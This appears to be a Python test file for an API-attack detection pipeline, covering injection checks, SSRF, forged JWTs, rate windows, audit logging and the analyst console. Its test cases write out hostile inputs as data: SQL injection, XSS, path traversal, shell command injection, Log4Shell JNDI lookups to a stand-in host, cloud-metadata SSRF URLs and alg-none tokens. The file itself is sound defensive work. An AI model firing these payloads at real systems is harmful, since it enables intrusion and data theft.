"""Tests for the API module (Phase 25): the checks one by one, the windows, the modules, the rules, the whole path from
/ingest/api to the audit log and the analyst console, and that the link (phishing) pipeline is unchanged."""
import json
import os
import sqlite3
import tempfile
from pathlib import Path

from app.assurance import Client, isolated

# Phase 27: API events may go to the local AI. These tests check the rules, so the model is made unreachable: an AI call
# falls back to the rules at once, and the results do not depend on whether Ollama runs next to the tests.
os.environ["OLLAMA_URL"] = "http://127.0.0.1:9"

failures = []
passed = 0


def check(name, ok, detail=""):
    global passed
    print(f"{'ok  ' if ok else 'FAIL'} {name} {detail}")
    passed += bool(ok)
    if not ok:
        failures.append(name)


from app import ai, adaptive, decision, fusion
from app.apisec import collect, probe as probing, simulate
from app.apisec.inventory import load_inventory, normalize_path
from app.apisec.records import ApiBatch, ApiRecord
from app.apisec.tags import tag_signals, validate_tags
from app.apisec.windows import Windows
from app.security_modules.registry import API_REGISTRY, REGISTRY, registry_for
from app.security_modules.utils import load_data
from app.signals import API_SIGNALS, SIGNALS

CONFIG = load_data("apisec.json")
INVENTORY = load_inventory()


def probe(**fields):
    record = {"client_ip": "198.51.100.1", "method": "GET", "path": "/api/v1/search", "status": 200, "user_agent": "Mozilla/5.0", **fields}
    return probing.probe(ApiRecord(**record), INVENTORY, CONFIG).counts


def has(counts, name):
    return counts.get(name, 0) > 0


# ---------- 1. catalog and configuration ----------
check("the link catalog is unchanged: 33 signals, none of them api.*", len(SIGNALS) == 33 and not any(name.startswith("api.") for name in SIGNALS))
check("47 API signals, each owned by one of the four API modules", len(API_SIGNALS) == 47 and {s.module for s in API_SIGNALS.values()} == set(API_REGISTRY))
check("the link registry still has exactly its 4 modules", list(REGISTRY) == ["url_analyzer", "domain_analyzer", "typosquatting", "reputation"])
check("events of type api get the API modules, every other type the link modules",
      registry_for("api") is API_REGISTRY and registry_for("api_gateway") is API_REGISTRY and registry_for("email") is REGISTRY and registry_for("apiary") is REGISTRY)
check("every API risk signal has an OWASP/ATT&CK tag entry and every id has a name", validate_tags(CONFIG, API_SIGNALS) == [], str(validate_tags(CONFIG, API_SIGNALS)))
check("only OWASP API Security Top 10 (2023) categories are used",
      all(item.endswith(":2023") and item.startswith("API") for tags in CONFIG["tags"].values() for item in tags["owasp"]))
fusion.validate_correlation(load_data("api_correlation.json"))
check("the API correlation rules validate (known risk signals only)", True)
decision.validate_rules(load_data("api_rules.json"))
check("the API rules validate and end with a catch-all", load_data("api_rules.json")["rules"][-1]["when"] == {})
routing = load_data("api_routing.json")
adaptive.validate_routing(routing)
check("API routing has an AI layer, and only its last rule sends clients to the AI",
      routing["ai_layer"] is True and [r["path"] for r in routing["rules"]].count("ai") == 1 and routing["rules"][-1]["path"] == "ai")
broken = {**routing, "ai_layer": False}
try:
    adaptive.validate_routing(broken)
    check("an AI rule in a routing file without an AI layer is refused", False)
except ValueError:
    check("an AI rule in a routing file without an AI layer is refused", True)
check("the link AI is never offered the API_ATTACK type", "API_ATTACK" not in ai.LINK_ATTACK_TYPES if hasattr(ai, "LINK_ATTACK_TYPES") else "API_ATTACK" not in decision.LINK_ATTACK_TYPES)
check("tags come once each, in signal order", tag_signals(["api.id_enumeration", "api.foreign_object", "api.sql_injection"]) ==
      {"owasp": [{"id": "API1:2023", "name": "Broken Object Level Authorization"}],
       "attack": [{"id": "T1213", "name": "Data from Information Repositories"}, {"id": "T1190", "name": "Exploit Public-Facing Application"}]})

# ---------- 2. the inventory ----------
check("paths are normalized (query, double and trailing slashes)", normalize_path("/api//v1/users/7/?x=1") == "/api/v1/users/7")
match = INVENTORY.match("GET", "/api/v1/users/1001")
check("a template matches and yields the object id", match.endpoint is not None and match.params == {"id": "1001"})
check("a fixed path wins over the {id} template", INVENTORY.match("GET", "/api/v1/users/me").endpoint.template == "/api/v1/users/me")
check("a known path with an undeclared method is told apart from an unknown path",
      INVENTORY.match("PUT", "/api/v1/orders").path_known and INVENTORY.match("PUT", "/api/v1/orders").endpoint is None and not INVENTORY.match("GET", "/nope").path_known)

# ---------- 3. the request checks ----------
cases = [
    ("sql", {"query": "q=' OR 1=1--"}), ("sql", {"query": "q=x%27%20UNION%20SELECT%20password%20FROM%20users"}), ("sql", {"query": "id=1;WAITFOR DELAY '0:0:5'"}),
    ("script", {"query": "q=%3Cscript%3Ealert(1)%3C/script%3E"}), ("script", {"body": {"bio": "<img src=x onerror=alert(1)>"}, "method": "POST"}),
    ("traversal", {"query": "file=..%2F..%2Fetc%2Fpasswd"}), ("traversal", {"query": "f=..\\..\\windows\\win.ini"}),
    ("command", {"query": "host=8.8.8.8;cat /etc/hosts"}), ("command", {"query": "name={{7*7}}"}),
    ("jndi", {"user_agent": "${jndi:ldap://x.example/a}"}), ("jndi", {"headers": {"X-Api-Version": "${${lower:j}ndi:dns://x.example}"}}),
]
for family, fields in cases:
    check(f"{family} found in {list(fields)[0]}: {str(list(fields.values())[0])[:40]}", has(probe(**fields), family))
clean = probe(query="q=red+running+shoes&limit=20", headers={"referer": "https://shop.example.com/products"})
check("a normal search raises no injection family", not any(has(clean, f) for f in ("sql", "script", "traversal", "command", "jndi")), str(clean))
check("an apostrophe in a name is not SQL injection", not has(probe(query="name=O'Brien&city=St.+John's"), "sql"))

for target in ["http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:6379/", "http://2130706433/", "http://localhost/admin",
               "gopher://10.0.0.5:11211/_stats", "file:///etc/passwd", "http://metadata.google.internal/computeMetadata/v1/", "10.1.2.3:8080"]:
    check(f"SSRF target found: {target[:40]}", has(probe(method="POST", path="/api/v1/webhooks", body={"url": target}), "internal_address"))
for target in ["https://hooks.example.com/orders", "https://8.8.8.8/dns", "order.created"]:
    check(f"a public or plain value is not SSRF: {target}", not has(probe(method="POST", path="/api/v1/webhooks", body={"url": target}), "internal_address"))

check("an unknown path is unlisted", has(probe(path="/api/v1/debug"), "unlisted_endpoint"))
check("a known path with a wrong method is a method mismatch", has(probe(method="PUT", path="/api/v1/orders"), "method_mismatch"))
check("the old v0 endpoint is retired", has(probe(path="/api/v0/users/5"), "retired_endpoint"))
attempt = probe(path="/api/v1/admin/users", status=403, auth={"subject": "u1", "role": "user"})
worked = probe(path="/api/v1/admin/users", status=200, auth={"subject": "u1", "role": "user"})
check("a user calling an admin function is a role mismatch, and 'worked' only when it got 2xx",
      has(attempt, "role_mismatch") and not has(attempt, "role_mismatch_ok") and has(worked, "role_mismatch_ok"))
check("an admin calling the admin function is fine", not has(probe(path="/api/v1/admin/users", auth={"subject": "a", "role": "admin"}), "role_mismatch"))
written = probe(method="PATCH", path="/api/v1/users/7", body={"name": "x", "role": "admin"})
check("writing role is a privileged write (mass assignment)", has(written, "privileged_write") and has(written, "privileged_write_ok"))
extra = probe(method="PATCH", path="/api/v1/users/7", body={"name": "x", "nickname": "y"})
check("an extra harmless field is undeclared but not privileged", has(extra, "undeclared_fields") and not has(extra, "privileged_write"))
check("declared fields only: nothing", not has(probe(method="PATCH", path="/api/v1/users/7", body={"name": "x", "phone": "1"}), "undeclared_fields"))
check("the object of another owner, returned, is foreign", has(probe(path="/api/v1/users/9", owner="bob", auth={"subject": "eve"}), "foreign_object"))
check("the caller's own object is not foreign", not has(probe(path="/api/v1/users/9", owner="eve", auth={"subject": "eve"}), "foreign_object"))
check("a refused request for someone else's object is not foreign", not has(probe(path="/api/v1/users/9", status=403, owner="bob", auth={"subject": "eve"}), "foreign_object"))
check("a page size of 100000 is oversized", has(probe(path="/api/v1/products", query="limit=100000"), "oversized"))
check("a body nested 10 levels is oversized", has(probe(method="POST", path="/api/v1/orders", body=json.loads('{"a":' * 10 + "1" + "}" * 10)), "oversized"))
check("sqlmap is a scanner, not just a script", has(probe(user_agent="sqlmap/1.8"), "scanner_agent") and not has(probe(user_agent="sqlmap/1.8"), "scripted_agent"))
check("python-requests and an empty agent are scripted", has(probe(user_agent="python-requests/2.32"), "scripted_agent") and has(probe(user_agent=""), "scripted_agent"))
check("a browser is neither", not has(probe(), "scripted_agent") and not has(probe(), "scanner_agent"))

now = 1_790_000_000
none_token = simulate.jwt("admin", now + 3600, alg="none")
good_token = simulate.jwt("u1", now + 3600)
stale_token = simulate.jwt("u1", now - 60)
check("an alg-none token accepted with 2xx", has(probe(ts=now, auth={"jwt": none_token}), "unsigned_token_ok"))
check("an alg-none token refused is still reported, not as accepted",
      has(probe(ts=now, status=401, auth={"jwt": none_token}), "unsigned_token") and not has(probe(ts=now, status=401, auth={"jwt": none_token}), "unsigned_token_ok"))
check("the token is also read from the Authorization header", has(probe(ts=now, headers={"Authorization": "Bearer " + none_token}), "unsigned_token"))
check("an expired token answered with 2xx is reported", has(probe(ts=now, auth={"jwt": stale_token}), "expired_token_ok"))
check("an expired token that was refused is normal", not has(probe(ts=now, status=401, auth={"jwt": stale_token}), "expired_token_ok"))
upper_none = simulate.b64({"alg": "NONE", "typ": "JWT"}) + "." + simulate.b64({"sub": "a"}) + ".abc"
no_signature = simulate.b64({"alg": "HS256", "typ": "JWT"}) + "." + simulate.b64({"sub": "a"}) + "."
check("alg 'NONE' in capitals is unsigned too", has(probe(auth={"jwt": upper_none}), "unsigned_token"))
check("a token with an empty signature is unsigned whatever its header says", has(probe(auth={"jwt": no_signature}), "unsigned_token"))
check("a valid signed token raises nothing", not any(has(probe(ts=now, auth={"jwt": good_token}), n) for n in ("unsigned_token", "expired_token_ok", "token_claims")))
claims = {**CONFIG, "tokens": {"expected_issuers": ["https-shop-auth"], "expected_audiences": []}}
check("a token from an unexpected issuer is reported when issuers are configured",
      probing.probe(ApiRecord(client_ip="1.2.3.4", method="GET", path="/api/v1/orders", status=200, ts=now, auth={"jwt": good_token}), INVENTORY, claims).counts.get("token_claims") == 1)
check("garbage in the token field is ignored", probe(auth={"jwt": "not.a.jwt"}).get("unsigned_token") is None)

secret = probe(path="/api/v1/users/me", response={"sample": '{"aws": "AKIAIOSFODNN7EXAMPLE"}'})
check("an AWS key in a response is a secret", has(secret, "secret"))
login = probe(method="POST", path="/api/v1/auth/login", body={"username": "u"}, response={"sample": '{"access_token": "' + good_token + '"}'})
check("a token in the login answer is not a leak (login issues tokens)", not has(login, "secret"))
check("e-mails and Luhn-valid card numbers are counted, other digit runs are not",
      probe(response={"sample": "a@example.org b@example.org 4111 1111 1111 1111 1234567890123"}).get("personal_data") == 3)
check("a Python traceback is a stack trace", has(probe(response={"sample": "Traceback (most recent call last):"}), "stack_trace"))
check("a MySQL syntax error is a database error", has(probe(response={"sample": "You have an error in your SQL syntax near ''"}), "database_error"))
check("a login is read as failed (401) or successful (200), and the account comes from the body",
      probing.probe(ApiRecord(client_ip="1.1.1.1", method="POST", path="/api/v1/auth/login", status=401, body={"username": "ann"}), INVENTORY, CONFIG).login == 1
      and probing.probe(ApiRecord(client_ip="1.1.1.1", method="POST", path="/api/v1/auth/login", status=200, body={"email": "ann"}), INVENTORY, CONFIG).account == "ann")
check("a log's own login_success wins over the status", probing.probe(ApiRecord(client_ip="1.1.1.1", method="POST", path="/api/v1/auth/login", status=200,
                                                                                    login_success=False, body={"username": "a"}), INVENTORY, CONFIG).login == 1)
empty_inventory = probing.probe(ApiRecord(client_ip="1.1.1.1", method="GET", path="/anything", status=200), load_inventory({"endpoints": []}), CONFIG)
check("without an inventory the inventory checks stay silent", not empty_inventory.counts.get("unlisted_endpoint"))

# ---------- 4. records ----------
check("an ISO time and an epoch time read the same", ApiRecord(client_ip="1", method="get", path="/", status=200, ts="2026-11-17T00:00:00Z").epoch()
      == ApiRecord(client_ip="1", method="GET", path="/", status=200, ts=1794873600).epoch())
check("the method is upper-cased", ApiRecord(client_ip="1", method="post", path="/", status=200).method == "POST")
for name, bad in [("a status of 99", {"status": 99}), ("41 headers", {"headers": {f"h{n}": "v" for n in range(41)}}), ("a body nested 20 levels", {"body": json.loads('{"a":' * 20 + "1" + "}" * 20)})]:
    try:
        ApiRecord(**{"client_ip": "1", "method": "GET", "path": "/", "status": 200, **bad})
        check(f"{name} is refused", False)
    except ValueError:
        check(f"{name} is refused", True)

# ---------- 5. windows ----------
store = Windows(seconds=300, max_keys=3, max_items=4)
for n in range(6):
    store.add("client", "a", 1000 + n, (n,))
check("a key keeps at most max_items", len(store.recent("client", "a")) == 4)
store.add("client", "b", 1000, (1,))
store.add("client", "b", 1400, (2,))
check("items older than the window (from the newest item of the key) are dropped", [i[1] for i in store.recent("client", "b")] == [2])
for key in ("c", "d", "e"):
    store.add("client", key, 1000, (0,))
check("the least recently used keys go first when there are too many", store.size() == 3 and store.recent("client", "a") == [])
check("longest run of consecutive ids", collect.longest_run({1, 2, 3, 7, 8, 10}) == 3 and collect.longest_run(set()) == 0)

# ---------- 5b. window facts and module thresholds ----------
from app.schemas import SecurityEvent

def facts_window(items, size=15):
    store = Windows(300, 100, 1000)
    for item in items:
        store.add("client", "c", item[0], item[1:] + (False,) * (10 - len(item)))  # Phase 27: not an attempt unless given
    return collect.window_facts(store, "c", size, CONFIG)

# item: (ts, status, endpoint, object, flow, flow_limit, login, account_ref, token_ref[, attempt])
refused = facts_window([(1000 + n, 404, 4, 1000 + n, None, None, 0, None, None) for n in range(12)])
check("object requests answered 404 count as refused (the API hides objects that are not yours)", refused["object_denied"] == 12 and refused["sequential_run"] == 12)
quick = facts_window([(1000 + n * 0.2, 200, 8, None, None, None, 0, None, None) for n in range(15)])
check("15 requests in 3 seconds are 15 per minute, not 300 (the rate is measured over at least 60 seconds)", quick["rate_per_minute"] == 15.0, str(quick["rate_per_minute"]))
flows = facts_window([(1000 + n, 200, 1, None, "otp", 5, 0, None, None) for n in range(12)])
check("12 one-time codes against a limit of 5 is 2.4 times the limit", flows["flow_ratio"] == 2.4)


def module_says(module, **facts):
    base = {"batch_requests": 1, "inventory_endpoints": 15, "request": {}, "auth": {}, "response": {"samples": 1}, "window": {"requests": 1}, "source": {}}
    event = SecurityEvent(event_id="T-1", event_type="api", payload={"client": "1.2.3.4", "facts": {**base, **facts}})
    return {item.signal: item.severity.value for item in API_REGISTRY[module].analyze(event)}


check("25 objects with a run of only 3 is not enumeration", "api.id_enumeration" not in module_says("api_behaviour", window={"requests": 25, "distinct_objects": 25, "sequential_run": 3}))
check("25 objects with a run of 12 is HIGH enumeration", module_says("api_behaviour", window={"requests": 25, "distinct_objects": 25, "sequential_run": 12}).get("api.id_enumeration") == "HIGH")
check("60 objects in any order is MEDIUM enumeration", module_says("api_behaviour", window={"requests": 60, "distinct_objects": 60, "sequential_run": 2}).get("api.id_enumeration") == "MEDIUM")
check("10 failed logins out of 40 is not a failed-login storm (share 0.25)", "api.login_failures" not in module_says("api_auth", window={"login_attempts": 40, "login_failures": 10}))
check("10 failed out of 11 is HIGH, 6 out of 7 MEDIUM", module_says("api_auth", window={"login_attempts": 11, "login_failures": 10}).get("api.login_failures") == "HIGH"
      and module_says("api_auth", window={"login_attempts": 7, "login_failures": 6}).get("api.login_failures") == "MEDIUM")
check("an alg-none token the API accepted is CRITICAL, a refused one HIGH",
      module_says("api_auth", auth={"unsigned_token": 1, "unsigned_token_ok": 1}).get("api.unsigned_token") == "CRITICAL"
      and module_says("api_auth", auth={"unsigned_token": 1}).get("api.unsigned_token") == "HIGH")
check("a quiet client gives only neutral signals", set(module_says("api_behaviour")) == {"api.behaviour_normal"} and set(module_says("api_auth")) == {"api.auth_normal"}
      and set(module_says("api_response", response={"samples": 2})) == {"api.response_clean"} and set(module_says("api_request")) == {"api.request_clean"})
check("no response samples is a gap, not a clean bill", set(module_says("api_response", response={"samples": 0})) == {"api.no_response_data"})

# ---------- 6. the whole path through the API ----------
LINK = "https://paypal-secure-login.verify-now.xyz/signin"
with tempfile.TemporaryDirectory() as name, isolated(Path(name)):
    os.environ["EVAL_DIR"] = str(Path(name) / "ev")
    collect.reset_windows()
    from app.audit import get_store
    from app.main import app
    with Client(app) as api:
        status = api.get("/apisec/status").json()
        check("/apisec/status lists 4 modules, 15 endpoints, a 300 s window and the AI layer",
              len(status["modules"]) == 4 and status["inventory_endpoints"] == 15 and status["window_seconds"] == 300 and status["ai_layer"] is True)
        check("/modules still lists only the 4 link modules", len(api.get("/modules").json()) == 4)

        answers = {}
        start = 1_790_000_000
        for number, scenario in enumerate(simulate.SCENARIOS):
            reply = api.post("/ingest/api", json=simulate.build(scenario, start + number * 600))
            answers[scenario] = reply.json() if reply.status_code == 200 else {"verdicts": [], "error": reply.status_code}
        problems = {scenario: simulate.judge(scenario, answer) for scenario, answer in answers.items()}
        check("all 19 simulated attacks are raised with their signals", all(not p for p in problems.values()), str({k: v for k, v in problems.items() if v}))
        check("no normal user is raised in any batch", not any(any(item["client"] in simulate.NORMAL for item in a["verdicts"]) for a in answers.values()))
        bola = answers["bola"]
        attacker = next(item for item in bola["verdicts"] if item["client"] == "198.51.100.10")
        check("BOLA: rate-limited (QUARANTINE) automatically, tagged API1, the leak correlation fired",
              attacker["final_action"] == "QUARANTINE" and attacker["execution"] == "automatic" and "API1:2023" in attacker["owasp"]
              and "data_leaving_after_enumeration" in attacker["correlations"], str(attacker["final_action"]))
        check("the batch answer counts records, clients and allowed clients", bola["records"] == len(simulate.build("bola")["records"]) and bola["clients"] == 9 and bola["allowed"] == 8)
        check("Log4Shell is critical and quarantined", next(i for i in answers["log4shell"]["verdicts"])["rules"] == ["api_critical"])
        check("credential stuffing is quarantined (the stuffing correlation lifts it)",
              next(i for i in answers["credential_stuffing"]["verdicts"])["final_action"] == "QUARANTINE")
        check("SSRF waits for a person in analyst_review", next(i for i in answers["ssrf"]["verdicts"])["queue"] == "analyst_review")

        db = sqlite3.connect(str(Path(name) / "audit.db"))
        log = " ".join(row[0] for row in db.execute("SELECT payload FROM audit_log"))
        kinds = dict(db.execute("SELECT kind, COUNT(*) FROM audit_log GROUP BY kind").fetchall())
        check("one api_batch entry per batch", kinds.get("api_batch") == len(simulate.SCENARIOS))
        check("allowed clients are counted, not stored: decisions only for raised clients",
              kinds.get("decision") == sum(len(a["verdicts"]) for a in answers.values()))
        leaked = [text for text in ("198.51.100.", "203.0.113.", "/api/v1/", "AKIAIOSFODNN7EXAMPLE", "ldap", "user90", "victim", "UNION", "@example.org", "eyJ")
                  if text in log]
        check("the audit log holds no address, path, account, token, payload or response text", not leaked, str(leaked))
        targets = {row[0][:3] for row in db.execute("SELECT target_ref FROM records")}
        check("every stored API decision has a client target (cl_...)", targets == {"cl_"}, str(targets))
        check("the hash chain verifies", api.get("/audit/verify").json()["ok"])

        # the same client in a later batch maps to the same reference
        again = api.post("/ingest/api", json=simulate.build("sql_injection", start + 50 * 600)).json()
        first = next(i for i in answers["sql_injection"]["verdicts"])["client_ref"]
        check("the same address gives the same keyed reference in another batch", next(i for i in again["verdicts"])["client_ref"] == first)

        # an account is 'spread' only by logins that worked: failed attempts from many addresses are not a takeover
        spray = [{"client_ip": f"192.0.2.{50 + n}", "method": "POST", "path": "/api/v1/auth/login", "status": 401, "ts": start + 80000 + n,
                  "body": {"username": "carol"}} for n in range(5)]
        sprayed = collect.ingest(ApiBatch(records=spray))
        check("failed logins to one account from 5 addresses do not mark the account as spread", not any("api.account_spread" in v["signals"] for v in sprayed["verdicts"]))
        mixed = [{**record, "client_ip": f"192.0.2.{70 + n}", "status": 401 if n < 2 else 200, "body": {"username": "dave"}} for n, record in enumerate(spray)]
        three = collect.ingest(ApiBatch(records=mixed))
        check("2 failed and 3 successful addresses count as 3, below the limit of 4", not any("api.account_spread" in v["signals"] for v in three["verdicts"]))
        worked = [{**record, "status": 200, "ts": record["ts"] + 10} for record in spray]
        taken = collect.ingest(ApiBatch(records=worked))
        check("successful logins to one account from 5 addresses do", len(taken["verdicts"]) == 5 and all("api.account_spread" in v["signals"] for v in taken["verdicts"]))

        # answers: an API grey case is malicious or benign, a link grey case phishing or benign
        os.environ["ANALYST_AUTH"] = "off"
        store_ = get_store()
        review = next(item for item in store_.list_approvals("pending", "analyst_review", 100) if item["target_ref"].startswith("cl_"))
        decide = lambda ident, decision: api.post(f"/approvals/{ident}/decide", json={"decision": decision, "analyst": "tester"})
        check("'phishing' is refused for an API client", decide(review["id"], "phishing").status_code == 422)
        check("'approve' is refused in the review queue", decide(review["id"], "approve").status_code == 422)
        check("'malicious' is accepted for an API client", decide(review["id"], "malicious").status_code == 200)
        check("the verdict is remembered for the client", store_.cache_entry(review["target_ref"]).get("analyst_verdict") == "malicious")
        api.post("/analyze/audited", json={"event_id": "L-1", "payload": {"url": LINK, "domain_age_days": 3}}, params={"mode": "baseline_only", "policy_mode": "advisory"})
        link_item = next((item for item in store_.list_approvals("pending", "approval", 100) if not item["target_ref"].startswith("cl_")), None)
        check("'malicious' is no answer for a link approval", link_item is not None and decide(link_item["id"], "malicious").status_code == 422)
        check("a link grey case takes phishing or benign, an API one malicious or benign",
              store_._decisions("analyst_review", "dm_" + "0" * 16) == ["phishing", "benign"] and store_._decisions("analyst_review", "cl_" + "0" * 16) == ["malicious", "benign"])
        record_ref = review["record_ref"]
        check("feedback 'phishing' on an API record is refused", api.post("/feedback", json={"record_ref": record_ref, "verdict": "phishing", "analyst": "t"}).status_code == 422)
        check("feedback 'malicious' on an API record is accepted", api.post("/feedback", json={"record_ref": record_ref, "verdict": "malicious", "analyst": "t"}).status_code == 200)
        os.environ.pop("ANALYST_AUTH")

        # the analyst console shows API rows with their OWASP category
        console = api.get("/dashboard/api/overview", params={"queue": 100}).json()["analyst"]
        api_rows = [item for item in console["queue"] if item["target_ref"].startswith("cl_") and item["evidence"]]
        check("the console queue has API rows marked as clients", api_rows and all(item["evidence"]["kind"] == "client" for item in api_rows))
        check("API rows carry OWASP API Top 10 tags and ATT&CK ids", any(item["evidence"]["owasp"] for item in api_rows)
              and all(t["id"].startswith("API") for item in api_rows for t in item["evidence"]["owasp"]))
        check("link rows have no OWASP tags", all(not item["evidence"]["owasp"] for item in console["queue"] if item["evidence"] and not item["target_ref"].startswith("cl_")))
        html = api.get("/dashboard").text
        check("the page knows the API answers and the action meaning", "malicious or benign?" in html and "rate-limit the client" in html)

        # refusals
        canary = "CANARY-" + "q" * 10
        bad = api.post("/ingest/api", json={"records": [{"client_ip": "1.2.3.4", "method": "GET", "path": "/" + canary, "status": 42}]})
        check("a bad record is refused with 422 and the answer does not echo it", bad.status_code == 422 and canary not in bad.text)
        too_many = api.post("/ingest/api", json={"records": [{"client_ip": "1.2.3.4", "method": "GET", "path": "/", "status": 200}] * 501})
        check("more than 500 records are refused", too_many.status_code == 422)
        check("an empty batch is refused", api.post("/ingest/api", json={"records": []}).status_code == 422)

        # block and allow lists (configured here, empty by default)
        listed = {**CONFIG, "blocklist": {"networks": ["198.51.100.0/28"], "file": "feeds/none.txt"},
                  "allowlist": {"networks": ["203.0.113.0/24"], "subjects": []}}
        blocked = collect.ingest(ApiBatch(records=[{"client_ip": "198.51.100.3", "method": "GET", "path": "/api/v1/products", "status": 200, "ts": start + 90000}]), config=listed)
        hit = blocked["verdicts"][0] if blocked["verdicts"] else {}
        check("a blocklisted client is blocked automatically (rule known_malicious, certain)",
              hit.get("final_action") == "BLOCK" and hit.get("execution") == "automatic" and hit.get("rules") == ["known_malicious"], str(hit.get("final_action")))
        trusted = collect.ingest(ApiBatch(records=[{"client_ip": "203.0.113.200", "method": "GET", "path": "/api/v1/search", "status": 200, "ts": start + 91000,
                                                    "query": f"q=' UNION SELECT {n} FROM users--"} for n in range(3)] +
                                                  [{"client_ip": "203.0.113.200", "method": "GET", "path": "/api/v1/search", "status": 500, "ts": start + 91001,
                                                    "response": {"sample": "You have an error in your SQL syntax"}}]), config=listed)
        hit = trusted["verdicts"][0] if trusted["verdicts"] else {}
        check("an allowlisted client that attacks goes to a person instead of being rate-limited",
              hit.get("rules") == ["api_allowlisted_but_risky"] and hit.get("queue") == "analyst_review", str(hit.get("rules")))
        quiet = collect.ingest(ApiBatch(records=[{"client_ip": "203.0.113.201", "method": "GET", "path": "/api/v1/products", "status": 200, "ts": start + 92000}]), config=listed)
        check("a quiet allowlisted client is allowed and not stored", quiet["verdicts"] == [] and quiet["allowed"] == 1)

        # the facts handed to the pipeline: the client address and numbers, nothing else
        captured = {}
        original = collect.analyze_governed

        def spy(event, *args):
            captured.setdefault("event", event)
            return original(event, *args)
        collect.analyze_governed = spy
        try:
            collect.ingest(ApiBatch(**simulate.build("ssrf", start + 93000)))
        finally:
            collect.analyze_governed = original
        values = []
        def walk(value):
            if isinstance(value, dict):
                for item in value.values():
                    walk(item)
            else:
                values.append(value)
        walk(captured["event"].payload["facts"])
        check("the event payload holds only numbers and true/false besides the client", all(isinstance(v, (int, float, bool)) for v in values)
              and set(captured["event"].payload) == {"client", "facts"})

        # the link pipeline is unchanged
        link = api.post("/analyze/governed", json={"event_id": "L-2", "payload": {"url": LINK}}, params={"mode": "baseline_only"}).json()
        check("a link event still runs the 4 link modules, the link rules and the link routing",
              link["fused"]["domain"] == "url" and [m["module"] for m in link["module_results"]] == ["url_analyzer", "domain_analyzer", "typosquatting", "reputation"]
              and link["fused"]["coverage"]["expected"] == sorted(REGISTRY))
        api_event = api.post("/analyze/governed", json={"event_id": "A-1", "event_type": "api", "payload": {"client": "1.2.3.4", "facts": {
            "batch_requests": 1, "inventory_endpoints": 15, "request": {}, "auth": {}, "response": {"samples": 0}, "window": {"requests": 1}, "source": {}}}}).json()
        check("an api event sent to /analyze/governed runs the API modules and is allowed when quiet",
              api_event["fused"]["domain"] == "api" and api_event["governed"]["policy"]["final_action"] == "ALLOW"
              and sorted(m["module"] for m in api_event["module_results"]) == sorted(API_REGISTRY))
        no_facts = api.post("/analyze/governed", json={"event_id": "A-2", "event_type": "api", "payload": {"client": "1.2.3.4"}}).json()
        check("an api event without facts fails safely: the modules report errors and the rule api_checks_failed raises an alert",
              all(m["status"] == "error" for m in no_facts["module_results"]) and no_facts["governed"]["outcome"]["baseline"]["rules_fired"] == ["api_checks_failed"]
              and no_facts["governed"]["policy"]["final_action"] == "ALERT", no_facts["governed"]["policy"]["final_action"])

print(f"\nPassed: {passed}   Failed: {len(failures)}")
if failures:
    print("FAILED:", failures)
    raise SystemExit(1)
